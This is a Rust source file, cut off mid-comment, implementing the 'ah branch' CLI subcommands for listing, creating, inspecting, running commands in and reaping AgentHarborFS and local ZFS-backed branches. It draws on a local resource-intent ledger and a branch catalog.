// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! REST-backed AgentHarborFS branch commands.

use std::io::{self, IsTerminal, Write};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::SystemTime;

use ah_config_types::branch::{BranchConfig, CommandHook, visible};
use ah_config_types::policy_floor::{
    ConfigScopeTier, FloorRefusal, KeyRequest, SecurityCriticalKey, SecurityValue, SessionPolicy,
    apply_policy_floor,
};
use ah_fs_snapshots::cleanup::{
    BranchActivity, BranchListing, CleanupExecution, branch_listing, reap_branch_closure,
};
use ah_fs_snapshots::resource_provider::{
    DestroyOutcome, ResourceProviderKind, local_resource_providers,
};
#[cfg(test)]
use ah_local_db::Database;
use ah_local_db::{
    BranchWorkspace, BranchWorkspaceStore, HookConsentStore, NewBranchWorkspace, ResourceIntent,
    ResourceIntentState, ResourceIntentStore, ResourceProvider as LedgerProvider,
};
use ah_rest_api_contract::{
    CreateAgentHarborFsBranchRequest, CreateAgentHarborFsShareRequest,
    ListAgentHarborFsBranchesQuery,
};
use anyhow::{Context, Result, bail};
use clap::{Args, Subcommand};
use config_core::provenance::Scope;
use serde_json::json;

use crate::agent::workspace::{
    WorkspaceCleanupArgs, WorkspacePrepareArgs, durable_zfs_cleanup_token,
};
use crate::branch_context::{
    BranchContext, BranchView, SpawnFailure, apply_branch_env, default_interactive_shell,
    run_in_branch,
};
use crate::config::{Config, ConfigResult};
use crate::rest_cli::{
    RestTargetArgs, TargetEndpoint, encode_path_segment_path, print_json, resolve_target_endpoint,
    write_stdout, write_stdout_line,
};
use crate::tui::FsSnapshotsType;
use ah_domain_types::WorkspacePrepareOutput;
use ah_fs_snapshots::WorkingCopyMode;
use ah_starting_point::BuildShell;

#[derive(Debug, Clone, Args)]
pub struct RestBranchArgs {
    /// With no subcommand, `ah branch` picks a local branch interactively and
    /// enters it (`specs/Composable-Branch-Agent-Workflow.md`).
    #[command(subcommand)]
    pub command: Option<RestBranchCommands>,
}

#[derive(Debug, Clone, Subcommand)]
pub enum RestBranchCommands {
    /// List task-management AgentHarborFS branches.
    List(RestBranchListArgs),
    /// Create a task-management AgentHarborFS branch from a snapshot.
    Create(Box<RestBranchCreateArgs>),
    /// Show branch metadata.
    Show(RestBranchShowArgs),
    /// Delete a branch.
    Delete(RestBranchDeleteArgs),
    /// Diff a branch from its base snapshot to its head snapshot.
    Diff(RestBranchDiffArgs),
    /// Preview a file from the branch head snapshot.
    File(RestBranchFileArgs),
    /// Issue a short-lived public share URL for a branch.
    Share(RestBranchShareArgs),
    /// List resource-owning branches with age/last-activity, flagging abandoned
    /// ones (Task-Resource-Management §6). Reads the local resource-intent ledger.
    Resources(BranchResourcesArgs),
    /// Reap a branch's transitive resource closure across every local provider
    /// (children before parents) — the local `ah branch rm` (§6).
    Rm(BranchRmArgs),
    /// Run CMD in a local branch's working copy with the branch context
    /// exported, and exit with CMD's status. Local branches only.
    Exec(BranchExecArgs),
    /// Enter a local branch: run CMD, or your `$SHELL`, in its working copy.
    Enter(BranchEnterArgs),
}

/// Arguments for `ah branch exec <BRANCH> -- CMD`.
#[derive(Debug, Clone, Args)]
pub struct BranchExecArgs {
    /// The branch: its id (`branch-…`) or the `--name` it was created with.
    #[arg(value_name = "BRANCH")]
    pub branch: String,
    /// The command and its arguments, after `--`. Executed directly, with no
    /// shell — write `-- sh -c '…'` when you want shell syntax.
    // `last = true` makes the `--` mandatory, which is what keeps `ah`'s own
    // global flags from swallowing the command's: in `exec b -- ls --json`,
    // `--json` belongs to `ls`.
    #[arg(last = true, required = true, num_args = 1.., value_name = "CMD")]
    pub command: Vec<std::ffi::OsString>,
}

/// Arguments for `ah branch enter <BRANCH> [-- CMD]`.
#[derive(Debug, Clone, Args)]
pub struct BranchEnterArgs {
    /// The branch: its id (`branch-…`) or the `--name` it was created with.
    #[arg(value_name = "BRANCH")]
    pub branch: String,
    /// A command to run instead of the interactive shell, after `--`.
    #[arg(last = true, num_args = 1.., value_name = "CMD")]
    pub command: Vec<std::ffi::OsString>,
}

/// Days of idleness after which a branch is flagged abandoned, when the caller
/// did not say. Shared by `ah branch resources` (where it is also a flag) and by
/// the local `ah branch list` / `ah branch show`, so every surface that reads the
/// local ledger flags the same branches.
const DEFAULT_ABANDONED_AFTER_DAYS: u32 = 7;

/// Arguments for `ah branch resources` (the resource-ownership branch listing).
#[derive(Debug, Clone, Args)]
pub struct BranchResourcesArgs {
    /// Flag branches idle longer than this many days as abandoned.
    #[arg(long, default_value_t = DEFAULT_ABANDONED_AFTER_DAYS)]
    pub abandoned_after_days: u32,
}

/// Arguments for `ah branch rm` (reap a branch's local resource closure).
#[derive(Debug, Clone, Args)]
pub struct BranchRmArgs {
    /// The branch id, or the `--name` it was created with, whose resource
    /// closure to reap.
    pub branch_id: String,
    /// Skip the confirmation prompt. Required whenever stdin is not a terminal:
    /// an unanswered prompt removes nothing and fails.
    #[arg(short = 'y', long)]
    pub yes: bool,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchListArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    #[arg(long = "workspace-path")]
    pub workspace_path: Option<String>,
    #[arg(long = "session")]
    pub session_id: Option<String>,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchCreateArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    /// Branch from a specific snapshot/starting-point instead of the live
    /// working copy. With `--remote-server`, this is the AgentHarborFS snapshot id and
    /// routes to `POST /api/v1/branches`; locally it selects a starting point
    /// (`clean`, `dirty`, or a starting-point id).
    #[arg(long = "from-snapshot")]
    pub from_snapshot: Option<String>,
    #[arg(long)]
    pub name: Option<String>,
    #[arg(long = "session")]
    pub session_id: Option<String>,
    /// Create the branch for the named executor instead of on this machine.
    ///
    /// Takes an executor id as `ah executor list` reports it. The target is
    /// resolved and its capabilities matched against `--working-copy`
    /// **before** anything is provisioned — no hook runs, no snapshot is
    /// taken, no workspace is allocated — so an executor with no
    /// copy-on-write provider is refused up front, naming the unmet
    /// requirement, which is the failure shape this campaign met as
    /// "packaged daemon cannot serve cow-overlay".
    ///
    /// Naming an executor routes the creation through the server's
    /// `POST /api/v1/branches`, because a branch for another machine is not
    /// this machine's to provision. The server refuses a target that is not
    /// an active executor of the caller's tenant, again before provisioning.
    #[arg(long = "executor", value_name = "ID")]
    pub executor: Option<String>,
    /// Create the branch under this ownership-root id instead of minting one.
    ///
    /// For callers that have already committed a durable record naming the
    /// branch (a session's supervision obligation, `specs/Agent-Session-Supervision.md`
    /// SS-1) and must hand the same id to the allocator, so that no branch
    /// exists that nothing names. The id must have the shape `ah` mints
    /// (`branch-<uuid>`). Local provisioning only. The resource intents a provider
    /// records are keyed by tokens derived from the id, so a retried create
    /// under the same id meets its own earlier intent instead of recording a
    /// second one.
    #[arg(long = "branch-id", value_name = "ID", hide = true)]
    pub branch_id: Option<String>,
    /// The branch is the workspace of a sandboxed session
    /// (`ah_core::branch_ops::FOR_SANDBOX_OPTION`): refuse a workspace whose
    /// copy would show a place that every sandbox hides, before a hook runs or
    /// anything is copied (only Linux judges it), and skip the hooks of the
    /// repository and of the workspace. Local provisioning only.
    #[arg(long = "for-sandbox", hide = true)]
    pub for_sandbox: bool,
    /// The branch is the working copy of a program the caller starts without
    /// binding it to the branch (`ah_core::branch_ops::FOR_LAUNCH_OPTION`):
    /// refuse a branch only bound programs see, before a hook runs or anything
    /// is made. Local provisioning only.
    #[arg(long = "for-launch", hide = true)]
    pub for_launch: bool,

    // ---- Provider-agnostic local provisioning (M17; supersedes the removed
    // `ah agent workspace prepare`). Active when no `--remote-server` is given. ----
    /// Working-copy isolation mode.
    #[arg(long = "working-copy", value_enum)]
    pub working_copy: Option<WorkingCopyMode>,
    /// Filesystem snapshot provider selection.
    #[arg(long = "fs-snapshots", value_enum)]
    pub fs_snapshots: Option<FsSnapshotsType>,
    /// Source repository/directory to branch from (default: current directory).
    #[arg(long = "cwd")]
    pub cwd: Option<PathBuf>,
    /// Create/check-out a git task branch of this name in the prepared branch.
    #[arg(long = "task-id")]
    pub task_id: Option<String>,
    /// Base branch to create the task branch from (with `--task-id`).
    #[arg(long = "base-branch")]
    pub base_branch: Option<String>,
    /// Run a command inside the freshly created branch (cwd = exec_path) instead
    /// of just reporting the path. Everything after `--exec` is the command.
    #[arg(long = "exec", num_args = 1.., value_name = "CMD", allow_hyphen_values = true)]
    pub exec: Vec<String>,
    /// Override the `[branch] pre-create` hook for this invocation (shell form).
    #[arg(long = "branch-pre-create")]
    pub branch_pre_create: Option<String>,
    /// Override the `[branch] post-create` hook for this invocation (shell form).
    #[arg(long = "branch-post-create")]
    pub branch_post_create: Option<String>,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchShowArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    pub branch_id: String,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchDeleteArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    pub branch_id: String,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchDiffArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    pub branch_id: String,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchFileArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    pub branch_id: String,
    pub path: String,
}

#[derive(Debug, Clone, Args)]
pub struct RestBranchShareArgs {
    #[command(flatten)]
    pub rest: RestTargetArgs,
    pub branch_id: String,
    /// Token lifetime, e.g. 30s, 15m, 2h, or 1d.
    #[arg(long = "expires")]
    pub expires: Option<String>,
    /// Include the bearer token in the share URL. Accepted for compatibility; branch shares are tokenized by default.
    #[arg(long = "token")]
    pub token: bool,
}

impl RestBranchArgs {
    pub async fn run(self, config_result: &ConfigResult, json: bool) -> Result<()> {
        let config = &config_result.config;
        match self.command {
            None => enter_selected_branch(config, json).await,
            Some(RestBranchCommands::List(args)) => args.run(config, json).await,
            Some(RestBranchCommands::Create(args)) => (*args).run(config_result, json).await,
            Some(RestBranchCommands::Show(args)) => args.run(config, json).await,
            Some(RestBranchCommands::Delete(args)) => args.run(config, json).await,
            Some(RestBranchCommands::Diff(args)) => args.run(config, json).await,
            Some(RestBranchCommands::File(args)) => args.run(config, json).await,
            Some(RestBranchCommands::Share(args)) => args.run(config, json).await,
            Some(RestBranchCommands::Resources(args)) => args.run(json).await,
            Some(RestBranchCommands::Rm(args)) => args.run(json).await,
            Some(RestBranchCommands::Exec(args)) => args.run(config, json).await,
            Some(RestBranchCommands::Enter(args)) => args.run(config, json).await,
        }
    }

    /// Whether this invocation hands the terminal to a command of the user's
    /// choosing. `ah`'s own tracing must go to a file for those, or it would
    /// interleave with the command's output on the same stderr.
    pub fn runs_a_command(&self) -> bool {
        match &self.command {
            None | Some(RestBranchCommands::Exec(_)) | Some(RestBranchCommands::Enter(_)) => true,
            Some(RestBranchCommands::Create(args)) => !args.exec.is_empty(),
            _ => false,
        }
    }
}

fn parse_rfc3339_to_system_time(ts: &str) -> Option<SystemTime> {
    chrono::DateTime::parse_from_rfc3339(ts)
        .ok()
        .map(|dt| dt.with_timezone(&chrono::Utc).into())
}

/// `true` when this invocation named no REST target at all, so the command must
/// answer from the **local resource-intent ledger** instead of a server.
///
/// `ah branch create` has routed local-vs-remote since M17; `list`, `show` and
/// `delete` did not — they went unconditionally to a REST surface that knows
/// nothing about locally provisioned branches, so a host holding live ZFS clones
/// reported no branches at all (and `ah branch delete` refused the very ids
/// `ah branch resources` had just printed).
///
/// The predicate is deliberately *wider* than `create`'s `--remote-server`-only
/// check: every resolvable REST target (`--remote-server`, `--api-base-url`,
/// `AH_REMOTE_SERVER`, `AH_REST_BASE_URL`, a configured `remote-server`, or the
/// local resident daemon named by any of them) still takes the REST path
/// unchanged. Only the case that previously *could not work* — no target named
/// at all, which failed with "REST command requires --remote-server" — becomes
/// the local ledger path.
fn targets_local_ledger(rest: &RestTargetArgs, config: &Config) -> bool {
    matches!(
        resolve_target_endpoint(rest, config),
        TargetEndpoint::LocalDaemon
    )
}

/// Every branch (ownership root) the local resource-intent ledger knows about,
/// classified by age / idle time / abandonment.
///
/// This is the single local reader behind `ah branch resources`, the local
/// `ah branch list` and the local `ah branch show`, so those surfaces cannot
/// disagree about which branches this host owns — the disagreement that made the
/// stranded clones invisible in the first place.
async fn ledger_branch_listings(
    store: &ResourceIntentStore,
    abandoned_after_days: u32,
) -> Result<Vec<BranchListing>> {
    let branches = store.list_branches().await.context("Failed to list resource branches")?;
    let now = SystemTime::now();
    let threshold = std::time::Duration::from_secs(u64::from(abandoned_after_days) * 24 * 3600);
    // A branch whose every resource reached `terminated` was reaped: it owns
    // nothing, and listing it beside live branches (with a `terminated` row)
    // reads as something still to clean up.
    let mut live = Vec::with_capacity(branches.len());
    for branch in branches {
        let intents = store
            .list_for_branch(&branch.id)
            .await
            .with_context(|| format!("Failed to list resources of branch {}", branch.id))?;
        let reaped = !intents.is_empty()
            && intents.iter().all(|intent| intent.state == ResourceIntentState::Terminated);
        if !reaped {
            live.push(branch);
        }
    }
    Ok(live
        .iter()
        .map(|b| {
            let created = parse_rfc3339_to_system_time(&b.created_at).unwrap_or(now);
            let last_seen = parse_rfc3339_to_system_time(&b.last_seen).unwrap_or(now);
            branch_listing(&b.id, created, last_seen, now, threshold)
        })
        .collect())
}

/// The one human rendering of a ledger branch line — id, age, idle time and the
/// abandonment flag — shared by `ah branch resources` and the local
/// `ah branch list` / `ah branch show`. One implementation on purpose: these
/// surfaces answer the same question from the same rows, and must not grow two
/// vocabularies for it.
fn branch_listing_line(listing: &BranchListing) -> String {
    let flag = if listing.activity == BranchActivity::Abandoned {
        " [ABANDONED]"
    } else {
        ""
    };
    format!(
        "  {} — age {}d, idle {}d{flag}",
        listing.branch_id,
        listing.age.as_secs() / 86400,
        listing.idle.as_secs() / 86400,
    )
}

/// The JSON object for a ledger branch, carrying exactly the facts
/// [`branch_listing_line`] prints.
fn branch_listing_json(listing: &BranchListing) -> serde_json::Value {
    json!({
        "branch_id": listing.branch_id,
        "age_secs": listing.age.as_secs(),
        "idle_secs": listing.idle.as_secs(),
        "abandoned": listing.activity == BranchActivity::Abandoned,
    })
}

// ---------------------------------------------------------------------------
// Branch trees (WA3b D1, D5)
// ---------------------------------------------------------------------------

/// The branch this process runs inside, when an outer launcher exported its
/// branch context (`AH_BRANCH_ID` and its paths) and the claim is confirmed
/// here (`crate::branch_context::claim_presence`). An unconfirmed claim is no
/// enclosing branch: it proves nothing about where the process is.
pub(crate) fn enclosing_branch_id() -> Option<String> {
    let id = std::env::var(crate::branch_context::ENV_BRANCH_ID)
        .ok()
        .filter(|id| !id.trim().is_empty())?;
    let view = crate::branch_context::inherited_branch_view()?;
    matches!(
        crate::branch_context::claim_presence(&view),
        crate::branch_context::ViewPresence::Inside
    )
    .then_some(id)
}

/// The session that is creating a branch, when `ah` runs inside one.
fn creating_session_id() -> Option<String> {
    std::env::var("AH_SESSION_ID").ok().filter(|id| !id.trim().is_empty())
}

/// Whether `branch` lies below `ancestor` in the tree of genesis recorded in
/// the branch catalog (deleted branches included, since parentage outlives
/// them). `branch == ancestor` counts only when `or_self`.
async fn branch_descends_from(
    catalog: &BranchWorkspaceStore<'_>,
    branch: &str,
    ancestor: &str,
    or_self: bool,
) -> Result<bool> {
    if branch == ancestor {
        return Ok(or_self);
    }
    let mut current = branch.to_string();
    // Bounded: a corrupt record must not loop.
    for _ in 0..4096 {
        let Some(row) = catalog
            .get(&current)
            .await
            .with_context(|| format!("Failed to look up branch {current} in the branch catalog"))?
        else {
            return Ok(false);
        };
        match row.parent_branch_id {
            Some(parent) if parent == ancestor => return Ok(true),
            Some(parent) => current = parent,
            None => return Ok(false),
        }
    }
    Ok(false)
}

/// Inside branch `B`, `ah branch exec`/`enter` accept `B` and its
/// descendants and `ah branch delete` only its strict descendants
/// (`specs/CLI/snapshot.md`, "Branches inside branches"). Outside any branch
/// every branch is reachable.
async fn refuse_outside_enclosing_subtree(
    catalog: &BranchWorkspaceStore<'_>,
    target: &str,
    verb: &str,
    or_self: bool,
) -> Result<()> {
    let Some(enclosing) = enclosing_branch_id() else {
        return Ok(());
    };
    if branch_descends_from(catalog, target, &enclosing, or_self).await? {
        return Ok(());
    }
    let reach = if or_self {
        "that branch and its descendants"
    } else {
        "that branch's descendants only"
    };
    bail!(
        "`ah branch {verb}` run inside branch {enclosing} reaches {reach}; branch {target} is \
         not among them"
    )
}

/// The genesis parent recorded for `branch_id`: the catalog's, or for a
/// branch the catalog does not hold, the ledger obligation's.
async fn recorded_parent(
    store: &ResourceIntentStore,
    workspace: Option<&BranchWorkspace>,
    branch_id: &str,
) -> Option<String> {
    match workspace.and_then(|w| w.parent_branch_id.clone()) {
        Some(parent) => Some(parent),
        None => store.branch_parent(branch_id).await.unwrap_or(None),
    }
}

/// Every live branch on this host (each ledger branch and each catalog-only
/// one, as `list` shows them) with its recorded parent.
async fn live_branch_parents(
    store: &ResourceIntentStore,
    catalog: &BranchWorkspaceStore<'_>,
) -> Result<Vec<(String, Option<String>)>> {
    let recorded = catalog.list_live().await.context("Failed to list this host's branches")?;
    let mut live = Vec::new();
    for listing in ledger_branch_listings(store, DEFAULT_ABANDONED_AFTER_DAYS).await? {
        let workspace = recorded.iter().find(|row| row.branch_id == listing.branch_id);
        let parent = recorded_parent(store, workspace, &listing.branch_id).await;
        live.push((listing.branch_id, parent));
    }
    for row in &recorded {
        if !live.iter().any(|(id, _)| id == &row.branch_id) {
            live.push((row.branch_id.clone(), row.parent_branch_id.clone()));
        }
    }
    Ok(live)
}

/// What `ah branch show` adds about the tree (`specs/CLI/snapshot.md`,
/// `list`): the recorded parent, whether it is gone, and the live children.
struct TreeFacts {
    parent: Option<String>,
    parent_deleted: bool,
    children: Vec<String>,
}

impl TreeFacts {
    async fn of(
        store: &ResourceIntentStore,
        catalog: &BranchWorkspaceStore<'_>,
        workspace: Option<&BranchWorkspace>,
        branch_id: &str,
    ) -> Result<Self> {
        let parent = recorded_parent(store, workspace, branch_id).await;
        let live = live_branch_parents(store, catalog).await?;
        let parent_deleted = parent.as_ref().is_some_and(|p| !live.iter().any(|(id, _)| id == p));
        let children = live
            .into_iter()
            .filter(|(_, p)| p.as_deref() == Some(branch_id))
            .map(|(id, _)| id)
            .collect();
        Ok(Self {
            parent,
            parent_deleted,
            children,
        })
    }

    fn add_to_json(&self, row: &mut serde_json::Value) {
        if let Some(object) = row.as_object_mut() {
            object.insert("parent_branch_id".into(), json!(self.parent));
            object.insert("parent_deleted".into(), json!(self.parent_deleted));
            object.insert("children".into(), json!(self.children));
        }
    }

    fn write_lines(&self) -> Result<()> {
        if let Some(parent) = &self.parent {
            let gone = if self.parent_deleted {
                " (deleted)"
            } else {
                ""
            };
            write_stdout_line(format!("    parent: {parent}{gone}"))?;
        }
        if !self.children.is_empty() {
            write_stdout_line(format!("    children: {}", self.children.join(", ")))?;
        }
        Ok(())
    }
}

/// One branch of `ah branch list`, with what places it in the tree.
struct TreeEntry {
    branch_id: String,
    parent: Option<String>,
    created_by_session: Option<String>,
    lines: Vec<String>,
    json: serde_json::Value,
}

/// Order `entries` depth first, each child after its parent, and return each
/// with its depth. A branch whose parent is not listed (deleted, or outside
/// the subtree shown) is a root. With `subtree_of`, only that branch and its
/// descendants are kept.
fn order_branch_tree(entries: Vec<TreeEntry>, subtree_of: Option<&str>) -> Vec<(usize, TreeEntry)> {
    use std::collections::{BTreeMap, HashSet};
    let ids: HashSet<String> = entries.iter().map(|e| e.branch_id.clone()).collect();
    let mut children: BTreeMap<String, Vec<usize>> = BTreeMap::new();
    let mut roots = Vec::new();
    for (index, entry) in entries.iter().enumerate() {
        match &entry.parent {
            Some(parent)
                if ids.contains(parent) && Some(entry.branch_id.as_str()) != subtree_of =>
            {
                children.entry(parent.clone()).or_default().push(index)
            }
            _ => roots.push(index),
        }
    }
    if let Some(top) = subtree_of {
        roots.retain(|&index| entries[index].branch_id == top);
    }
    let mut order = Vec::with_capacity(entries.len());
    let mut stack: Vec<(usize, usize)> = roots.into_iter().rev().map(|i| (0, i)).collect();
    let mut seen = HashSet::new();
    while let Some((depth, index)) = stack.pop() {
        if !seen.insert(index) {
            continue;
        }
        order.push((depth, index));
        if let Some(kids) = children.get(&entries[index].branch_id) {
            stack.extend(kids.iter().rev().map(|&kid| (depth + 1, kid)));
        }
    }
    let mut slots: Vec<Option<TreeEntry>> = entries.into_iter().map(Some).collect();
    order
        .into_iter()
        .filter_map(|(depth, index)| slots[index].take().map(|entry| (depth, entry)))
        .collect()
}

/// Header above the local ledger's branch lines, and what it says when the
/// ledger owns nothing. Shared so `resources` and `list` stay one vocabulary.
const LEDGER_BRANCHES_HEADER: &str = "Resource branches:";
const NO_LEDGER_BRANCHES: &str = "No resource-owning branches found.";

/// One resource a branch still owns, as the ledger records it: which provider
/// holds it, what lifecycle state its obligation is in, and the substrate
/// identity (the recorded one, or the planned name while `creating`). This is
/// what makes a branch id actionable — it is the line that shows a user the
/// stranded ZFS clone behind the id they are about to hand `ah branch delete`.
fn intent_line(intent: &ResourceIntent) -> String {
    format!(
        "      [{}] {} {}",
        intent.provider.as_db_str(),
        intent.state.as_db_str(),
        intent.resource_identity.as_deref().unwrap_or(&intent.planned_name),
    )
}

/// The JSON object for one owned resource, carrying the facts
/// [`intent_line`] prints plus the resource kind.
fn intent_json(intent: &ResourceIntent) -> serde_json::Value {
    json!({
        "provider": intent.provider.as_db_str(),
        "state": intent.state.as_db_str(),
        "resource_kind": intent.resource_kind,
        "planned_name": intent.planned_name,
        "resource_identity": intent.resource_identity,
    })
}

/// The diagnostic for a branch id the local ledger has never heard of.
///
/// It names the surface that *does* enumerate ids, because the reported failure
/// mode was the opposite: a `delete` that refused an id no command had offered.
fn unknown_local_branch(branch_id: &str) -> String {
    format!(
        "no branch '{branch_id}' in the local resource-intent ledger — \
         run `ah branch list` to see the branches this host owns, \
         or pass --remote-server to address a branch on a server"
    )
}

/// Read a branch's owned resources, naming the branch if the read fails.
async fn ledger_branch_resources(
    store: &ResourceIntentStore,
    branch_id: &str,
) -> Result<Vec<ResourceIntent>> {
    store
        .list_for_branch(branch_id)
        .await
        .with_context(|| format!("Failed to list the resources owned by branch {branch_id}"))
}

/// The one human rendering of a branch's recorded working copy: the handle a
/// user types and the directory a command will run in.
fn workspace_line(workspace: &BranchWorkspace) -> String {
    let name = match &workspace.name {
        Some(name) => format!(" name={name}"),
        None => String::new(),
    };
    let gone = if workspace_is_gone(workspace) {
        "\n      ! its workspace is not there: its clone is unmounted or was destroyed \
         outside `ah branch rm` (for example by `ah gc zfs-snapshots`); check `zfs list` \
         before removing anything"
    } else {
        ""
    };
    format!(
        "      workspace: {} [{}, {}]{name}{gone}",
        workspace.exec_path, workspace.provider, workspace.working_copy
    )
}

/// Whether a branch's recorded workspace is not there although its record is
/// (`specs/Task-Resource-Management.md`, "Leases alone never destroy a
/// branch"): its ZFS clone is unmounted, or was destroyed by something other
/// than `ah branch rm`, and the record must say so rather than list the branch
/// as if nothing had happened. Only a ZFS clone is judged: its mount point is
/// in the host's mount table, where a view another provider keeps inside its
/// own mount namespace is not. A path that cannot be checked (permission) is
/// not reported, since nothing is known of it.
fn workspace_is_gone(workspace: &BranchWorkspace) -> bool {
    workspace.provider == "zfs" && matches!(Path::new(&workspace.exec_path).try_exists(), Ok(false))
}

/// The recorded-locator fields of a branch's JSON row, `null` when this host
/// recorded none (a branch created before locators existed, or by an interrupted
/// create).
fn workspace_json_fields(
    workspace: Option<&BranchWorkspace>,
) -> Vec<(&'static str, serde_json::Value)> {
    vec![
        (
            "name",
            workspace
                .and_then(|w| w.name.clone())
                .map_or(serde_json::Value::Null, Into::into),
        ),
        (
            "exec_path",
            workspace.map_or(serde_json::Value::Null, |w| w.exec_path.clone().into()),
        ),
        (
            "provider",
            workspace.map_or(serde_json::Value::Null, |w| w.provider.clone().into()),
        ),
        (
            "working_copy",
            workspace.map_or(serde_json::Value::Null, |w| w.working_copy.clone().into()),
        ),
        (
            "workspace_gone",
            workspace.map_or(serde_json::Value::Null, |w| workspace_is_gone(w).into()),
        ),
    ]
}

/// Render a `{branch_id, age_secs, idle_secs, abandoned, name, exec_path,
/// provider, working_copy, resources}` row.
fn branch_with_resources_json(
    listing: &BranchListing,
    resources: &[ResourceIntent],
    workspace: Option<&BranchWorkspace>,
) -> serde_json::Value {
    let mut row = branch_listing_json(listing);
    let object = row.as_object_mut().expect("branch_listing_json builds a JSON object");
    for (key, value) in workspace_json_fields(workspace) {
        object.insert(key.to_string(), value);
    }
    object.insert(
        "resources".to_string(),
        serde_json::Value::Array(resources.iter().map(intent_json).collect()),
    );
    row
}

/// The JSON row for a branch that owns no ledger resources — a git worktree, a
/// Btrfs subvolume, an in-place branch. It carries the same keys, so a consumer
/// reads one shape.
fn catalog_only_branch_json(workspace: &BranchWorkspace) -> serde_json::Value {
    let mut row = json!({
        "branch_id": workspace.branch_id,
        "age_secs": serde_json::Value::Null,
        "idle_secs": serde_json::Value::Null,
        "abandoned": false,
        "resources": serde_json::Value::Array(Vec::new()),
    });
    let object = row.as_object_mut().expect("json! builds an object");
    for (key, value) in workspace_json_fields(Some(workspace)) {
        object.insert(key.to_string(), value);
    }
    row
}

/// Print a branch line, its recorded working copy, and one line per resource it
/// owns.
fn write_branch_with_resources(
    listing: &BranchListing,
    resources: &[ResourceIntent],
    workspace: Option<&BranchWorkspace>,
) -> Result<()> {
    write_stdout_line(branch_listing_line(listing))?;
    if let Some(workspace) = workspace {
        write_stdout_line(workspace_line(workspace))?;
    }
    for resource in resources {
        write_stdout_line(intent_line(resource))?;
    }
    Ok(())
}

impl BranchResourcesArgs {
    /// List resource-owning branches from the local ledger, computing per-branch
    /// age/idle and flagging abandoned ones. Pure classification lives in
    /// `ah_fs_snapshots::cleanup::branch_listing`.
    async fn run(self, json_output: bool) -> Result<()> {
        let db = crate::agent::branch::open_branch_intent_db().await?;
        let store = ResourceIntentStore::new(db.pool());
        let listings = ledger_branch_listings(&store, self.abandoned_after_days).await?;

        if json_output {
            let rows: Vec<_> = listings.iter().map(branch_listing_json).collect();
            print_json(&json!({ "branches": rows, "count": rows.len() }))?;
        } else if listings.is_empty() {
            write_stdout_line(NO_LEDGER_BRANCHES)?;
        } else {
            write_stdout_line(LEDGER_BRANCHES_HEADER)?;
            for l in &listings {
                write_stdout_line(branch_listing_line(l))?;
            }
        }
        Ok(())
    }
}

impl BranchRmArgs {
    /// Reclaim the branch, after confirming with the user unless `--yes`.
    ///
    /// The confirmation is the **only** thing `rm` adds to `delete`: both reach
    /// [`reclaim_local_branch`], so a branch whose obligation lives in its
    /// cleanup token (a git worktree, a Btrfs subvolume) is reclaimed by `rm`
    /// exactly as by `delete`. Before, `rm` reaped the ledger alone, found
    /// nothing for such a branch, retired it anyway and exited 0 — leaking the
    /// working copy with no command left that could reclaim it
    /// (issue `2026-10-07-branch-rm-retires-a-worktree-branch-without-reclaiming-it`, fixed in `55faa2ff58`).
    ///
    /// An unconfirmed `rm` removes nothing and **fails**: "Cancelled." with exit
    /// 0 was indistinguishable from a removal to any caller that was not
    /// reading the prompt, and a closed stdin answers it with nothing.
    async fn run(self, json_output: bool) -> Result<()> {
        if !self.yes && !json_output {
            write_stdout(format!(
                "Reap ALL resources owned by branch '{}'? [y/N] ",
                self.branch_id
            ))?;
            io::stdout().flush()?;
            let mut response = String::new();
            io::stdin().read_line(&mut response)?;
            if !response.trim().eq_ignore_ascii_case("y") {
                // The prompt left the cursor mid-line; end it so the error that
                // follows on stderr is not glued to it in a terminal.
                write_stdout_line("")?;
                bail!(
                    "branch '{}' was not removed: the removal was not confirmed. Pass --yes to \
                     remove it without a prompt (needed whenever stdin is not a terminal)",
                    self.branch_id
                );
            }
        }
        reclaim_local_branch(&self.branch_id, json_output).await
    }
}

/// Reap a branch the resource-intent **ledger** holds: the durable ZFS closure,
/// then every other local provider, children before parents. Called only by
/// [`reclaim_local_branch`], once it has established that the ledger holds the
/// branch; a branch the ledger does not hold is reclaimed through its cleanup
/// token instead.
async fn reap_ledger_branch(branch_id: &str, json_output: bool) -> Result<()> {
    let deployment_id = ah_domain_types::replica_ids::deployment_id_from_env();
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let store = ResourceIntentStore::new(db.pool());
    let mut executed = cleanup_durable_zfs_branch(branch_id, &store).await?;
    let binding = BranchWorkspaceStore::new(db.pool())
        .get(branch_id)
        .await
        .ok()
        .flatten()
        .and_then(|workspace| {
            workspace
                .interpose_binding()
                .map(|(endpoint, branch)| (PathBuf::from(endpoint), branch.to_string()))
        });
    executed.extend(cleanup_agentharborfs_ledger_branch(branch_id, &store, binding).await?);
    let providers: Vec<_> = local_resource_providers()
        .into_iter()
        .filter(|provider| provider.kind() != ResourceProviderKind::Zfs)
        .collect();
    executed.extend(
        reap_branch_closure(branch_id, &deployment_id, &providers)
            .await
            .with_context(|| format!("Failed to reap resource closure for {}", branch_id))?,
    );

    if json_output {
        let rows: Vec<_> = executed
            .iter()
            .map(|e| {
                json!({
                    "provider": e.provider.as_tag(),
                    "identity": e.identity,
                    "outcome": format!("{:?}", e.outcome),
                })
            })
            .collect();
        print_json(&json!({
            "branch_id": branch_id,
            "reaped": rows,
            "count": executed.len(),
        }))?;
    } else if executed.is_empty() {
        write_stdout_line(format!("No resources found for branch '{}'.", branch_id))?;
    } else {
        write_stdout_line(format!(
            "Reaped {} resource(s) for branch '{}' (children before parents):",
            executed.len(),
            branch_id
        ))?;
        for e in &executed {
            write_stdout_line(format!(
                "  [{}] {} — {:?}",
                e.provider.as_tag(),
                e.identity,
                e.outcome
            ))?;
        }
    }
    // The working copy is gone, so the locator becomes a tombstone: a stale
